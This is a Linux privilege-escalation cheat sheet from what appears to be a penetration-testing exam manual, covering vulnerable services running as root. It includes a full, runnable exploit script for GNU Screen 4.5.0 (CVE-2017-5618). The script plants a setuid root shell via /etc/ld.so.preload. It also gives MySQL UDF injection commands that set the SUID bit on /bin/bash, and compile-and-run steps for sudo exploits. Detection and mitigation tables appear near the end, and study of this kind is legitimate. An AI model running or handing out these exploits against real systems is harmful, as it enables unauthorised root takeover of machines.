# Vulnerable Services — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** A service running with elevated privileges (e.g., `root`) has a known vulnerability (CVE) or misconfiguration due to an outdated version.
>
> **FLOW:** ENUMERATE → IDENTIFY VERSION → MATCH CVE → ADAPT EXPLOIT → EXECUTE → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `ps aux` → `systemctl` → `dpkg -l` / `rpm -qa` → `searchsploit`
>
> **GOAL:** Exploit a known vulnerability in a privileged service to gain immediate root access.

---

## 🎯 OBJECTIVE

Exploit outdated or misconfigured services running with elevated privileges. By identifying the exact version of a service and cross-referencing it with known vulnerabilities (CVEs), attackers can deploy targeted exploits to achieve privilege escalation, often bypassing the need for complex misconfiguration chaining.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Find processes running as root (excluding kernel threads)
ps aux | grep "^root" | grep -v "^\["

# List running services
systemctl list-units --type=service --state=running

# Quick version enumeration script
for cmd in screen apache2 nginx mysql ssh sudo; do
    echo "[+] $cmd version:"
    $cmd -v 2>/dev/null || $cmd --version 2>/dev/null || $cmd -V 2>/dev/null
done
```

## Manual

### Package Version Identification

```bash
# Debian/Ubuntu
dpkg -l | grep -E "(screen|apache|nginx|mysql|sudo)"
apt show screen 2>/dev/null | grep Version

# RHEL/CentOS
rpm -qa | grep -E "(screen|httpd|nginx|mariadb|sudo)"
rpm -qi screen 2>/dev/null | grep Version
```

### Service-Specific Checks

```bash
# Screen
screen -v  # Vulnerable: Screen version 4.05.00 (GNU) 10-Dec-16

# Apache/Nginx
apache2 -v | grep -E "(2.2|2.4.0-2.4.29)"
nginx -v 2>&1

# MySQL/MariaDB
mysql --version | grep -E "(5.1|5.5|5.6)"

# SSH
ssh -V 2>&1 | grep -E "(OpenSSH_[1-7]\.|OpenSSH_8\.[0-3])"

# Sudo
sudo -V 2>/dev/null | head -1 | grep -E "1\.[0-8]\."
```

> [!CHECK]  
> **Red Flags:**
> - Services running as `root` that are not strictly necessary.
> - Versions matching known CVE ranges (e.g., Screen 4.5.0, Sudo < 1.9.5).
> - Custom or proprietary binaries in `/opt` or `/home` running as root.

---

# 🧭 02 — DECISION TREE

```text
                     SERVICE RUNNING AS ROOT
                          │
                          ▼
                 Identify Service & Exact Version
                          │
        ┌─────────────────┼─────────────────┐
        ▼                 ▼                 ▼
   Screen 4.5.0      Sudo < 1.9.5      MySQL/MariaDB
        │                 │                 │
        ▼                 ▼                 ▼
  CVE-2017-5618     CVE-2021-3156      Check for UDF
  (ld.so.preload)   (Baron Samedit)    exploitation
        │                 │                 │
        └─────────────────┼─────────────────┘
                          ▼
                 Custom / Unknown Binary?
                          │
                         YES
                          │
                          ▼
                 Analyze with strings / ltrace
                 Search ExploitDB / GitHub
                          │
                          ▼
                 Adapt & Execute Exploit
                          │
                          ▼
                        ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — GNU Screen 4.5.0 (CVE-2017-5618)

> [!WHEN]  
> `screen -v` returns `4.05.00`. This vulnerability allows local privilege escalation to root via an `/etc/ld.so.preload` file overwrite.

### EXPLOIT

```bash
# 1. Create the exploit script
cat << 'EOF' > screen_exploit.sh
#!/bin/bash
echo "~ gnu/screenroot ~"
echo "[+] First, we create our shell and library..."
cat << 'LIBEOF' > /tmp/libhax.c
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
#include <sys/stat.h>
__attribute__ ((__constructor__))
void dropshell(void){
    chown("/tmp/rootshell", 0, 0);
    chmod("/tmp/rootshell", 04755);
    unlink("/etc/ld.so.preload");
    printf("[+] done!\n");
}
LIBEOF
gcc -fPIC -shared -ldl -o /tmp/libhax.so /tmp/libhax.c
rm -f /tmp/libhax.c

cat << 'SHELLEOF' > /tmp/rootshell.c
#include <stdio.h>
int main(void){
    setuid(0);
    setgid(0);
    seteuid(0);
    setegid(0);
    execvp("/bin/sh", NULL, NULL);
}
SHELLEOF
gcc -o /tmp/rootshell /tmp/rootshell.c
rm -f /tmp/rootshell.c

echo "[+] Now we create our /etc/ld.so.preload file..."
cd /etc
umask 000
screen -D -m -L ld.so.preload echo -ne "\x0a/tmp/libhax.so"
echo "[+] Triggering..."
screen -ls
/tmp/rootshell
EOF

# 2. Execute the exploit
chmod +x screen_exploit.sh
./screen_exploit.sh
```

---

## Attack Vector 2 — Sudo Vulnerabilities

> [!WHEN]  
> `sudo -V` reveals a version susceptible to known CVEs (e.g., CVE-2021-3156 "Baron Samedit" or CVE-2021-4034 "PwnKit").

### EXPLOIT

```bash
# 1. Search for available exploits
searchsploit sudo 1.8
# OR
searchsploit polkit  # For CVE-2021-4034

# 2. Download, compile, and execute the specific exploit
# (Example for CVE-2021-3156)
gcc -o sudo_exploit sudo_exploit.c
./sudo_exploit
```

---

## Attack Vector 3 — MySQL/MariaDB UDF Exploitation

> [!WHEN]  
> MySQL/MariaDB is running as `root` and allows User-Defined Functions (UDF).

### EXPLOIT

```bash
# 1. Compile the malicious shared library (on attacker machine)
gcc -g -c raptor_udf2.c
gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc

# 2. Upload to target and inject via MySQL console
mysql -u root -p
mysql> USE mysql;
mysql> CREATE TABLE foo(line blob);
mysql> INSERT INTO foo VALUES(load_file('/tmp/raptor_udf2.so'));
mysql> SELECT * FROM foo INTO DUMPFILE '/usr/lib/mysql/plugin/raptor_udf2.so';
mysql> CREATE FUNCTION do_system RETURNS INTEGER SONAME 'raptor_udf2.so';
mysql> SELECT do_system('chmod +s /bin/bash');
mysql> \q

# 3. Execute SUID bash
/bin/bash -p
```

---

## Attack Vector 4 — Custom / Proprietary Services

> [!WHEN]  
> A non-standard binary is running as root, often found in `/opt`, `/home`, or `/usr/local/bin`.

### ANALYSIS & EXPLOIT

```bash
# 1. Extract readable strings (look for hardcoded credentials or commands)
strings /opt/custom_service | grep -iE "password|key|root|bash"

# 2. Trace library calls and system calls
ltrace /opt/custom_service 2>/dev/null
strace /opt/custom_service 2>/dev/null

# 3. Check for buffer overflows or command injection
# Fuzz inputs and monitor with gdb or strace
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
whoami /groups
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove compiled exploits, temporary files, and restore system state where the engagement requires cleanup.

### Remove Exploit Artifacts

```bash
# Clean up Screen exploit files
rm -f /tmp/libhax.so /tmp/libhax.c /tmp/rootshell /tmp/rootshell.c /tmp/screen_exploit.sh

# Clean up MySQL UDF files (if applicable)
rm -f /tmp/raptor_udf2.so /usr/lib/mysql/plugin/raptor_udf2.so

# Remove SUID binaries if created
rm -f /tmp/rootbash
```

### Verify Cleanup

```bash
ls -la /tmp/ | grep -E "(libhax|rootshell|exploit)"
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
VULNERABLE SERVICES
│
├── Service running as root?
│      └── YES → Identify exact version (`-v`, `dpkg -l`)
│
├── Known CVE exists? (Screen 4.5.0, Sudo < 1.9.5, etc.)
│      └── YES → Download/compile exploit (ExploitDB, GitHub)
│
├── MySQL running as root?
│      └── YES → Check for UDF exploitation path
│
├── Custom binary?
│      └── YES → Analyze with `strings` / `ltrace` / `strace`
│
└── Exploit executed?
       └── YES → Verify root → Clean up artifacts
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Find root processes|`ps aux \| grep "^root" \| grep -v "^\["`|
|Check package versions|`dpkg -l \| grep -E "(screen\|sudo\|mysql)"`|
|Search ExploitDB|`searchsploit <service_name> <version>`|
|Screen 4.5.0 check|`screen -v \| grep "4.05.00"`|
|Sudo version check|`sudo -V \| head -1`|
|Analyze custom binary|`strings /path/to/binary \| grep -i "password"`|
|Trace binary execution|`ltrace /path/to/binary`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Screen CVE-2017-5618|Unexpected `/etc/ld.so.preload` modifications|Update GNU Screen to >= 4.5.1|
|Sudo CVEs|Audit logs showing `sudo` crashes or unusual arguments|Update `sudo` to >= 1.9.5p2|
|MySQL UDF Abuse|Creation of functions in `mysql` database or `.so` files in plugin dirs|Run MySQL as `mysql` user, not `root`; disable `FILE` privilege|
|Custom Binary Exploits|Unusual process execution or network connections from `/opt`|Code review, ASLR/DEP compilation flags, run as least privilege|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "a service is running."**
> 
> The vulnerability is **the intersection of a known software flaw (CVE) and the elevated privileges under which that flawed software is executing.**

> [!TLDR]  
> **1. Find root service → 2. Get exact version → 3. Search ExploitDB/GitHub → 4. Adapt & compile exploit → 5. Execute → 6. Verify root → 7. Clean up.**

> [!WARNING]  
> **Always verify the exact version.** Exploits are highly version-dependent. Running a kernel or service exploit against an unpatched but version-mismatched target can crash the service or the entire system.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

